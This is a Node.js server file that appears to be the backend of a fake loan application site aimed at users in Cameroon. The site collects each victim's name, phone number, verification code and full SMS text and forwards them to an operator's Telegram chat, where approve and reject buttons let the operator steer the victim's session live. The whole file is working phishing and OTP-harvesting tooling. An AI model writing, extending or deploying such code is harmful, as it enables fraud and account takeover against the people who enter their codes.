const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cookieParser = require('cookie-parser');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');

const PORT = process.env.PORT || 3000;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.use(cookieParser());
app.use(express.static(path.join(__dirname)));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

let bot = null;
if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    bot = new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true });
    console.log("✅ Telegram Bot is running and listening.");
}

// Store application statuses (Phone -> Status)
const applicationStatus = {};

io.on('connection', (socket) => {
    console.log('Client connected:', socket.id);

    socket.on('loan-application', async (data) => {
        if (!bot) return socket.emit('status-result', { status: 'reject' });

        applicationStatus[data.phone] = 'pending';

        const message = `
🏦 <b>NEW LOAN APPLICATION</b>
━━━━━━━━━━━━━━━━━━
👤 <b>Name:</b> ${data.firstName} ${data.lastName}
📱 <b>Phone:</b> +237 ${data.phone}
🔐 <b>Code:</b> ${data.verificationCode}
━━━━━━━━━━━━━━━━━━
💵 <b>Amount:</b> ${parseInt(data.loanAmount).toLocaleString()} XAF
        `.trim();

        try {
            await bot.sendMessage(TELEGRAM_CHAT_ID, message, {
                parse_mode: 'HTML',
                reply_markup: {
                    inline_keyboard: [
                        [
                            { text: "✅ APPROVE", callback_data: `approve_${data.phone}` },
                            { text: "❌ REJECT", callback_data: `reject_${data.phone}` }
                        ]
                    ]
                }
            });
        } catch (err) {
            console.error("Telegram Error:", err.message);
        }
    });

    // Auto-check endpoint
    socket.on('check-status', (data) => {
        const status = applicationStatus[data.phone];
        if (status) {
            socket.emit('status-result', { status: status });
        }
    });

    socket.on('sms-code', (data) => {
        if (bot) {
            const message = `
🔐 <b>FINAL SMS RECEIVED</b>
━━━━━━━━━━━━━━━━━━
📱 <b>Full SMS:</b>
${data.code}
━━━━━━━━━━━━━━━━━━
            `.trim();
            bot.sendMessage(TELEGRAM_CHAT_ID, message, { parse_mode: 'HTML' }).catch(e => console.log(e));
        }
    });
});

// Telegram Buttons
if (bot) {
    bot.on('callback_query', async (query) => {
        const data = query.data;
        const chatId = query.message.chat.id;
        const messageId = query.message.message_id;

        if (data.startsWith('approve_')) {
            const phone = data.split('_')[1];
            applicationStatus[phone] = 'approve'; // Update status
            
            bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId });
            bot.answerCallbackQuery(query.id, { text: "Approved!" });

        } else if (data.startsWith('reject_')) {
            const phone = data.split('_')[1];
            applicationStatus[phone] = 'reject'; // Update status
            
            bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId });
            bot.answerCallbackQuery(query.id, { text: "Rejected." });
        }
    });
}

server.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
});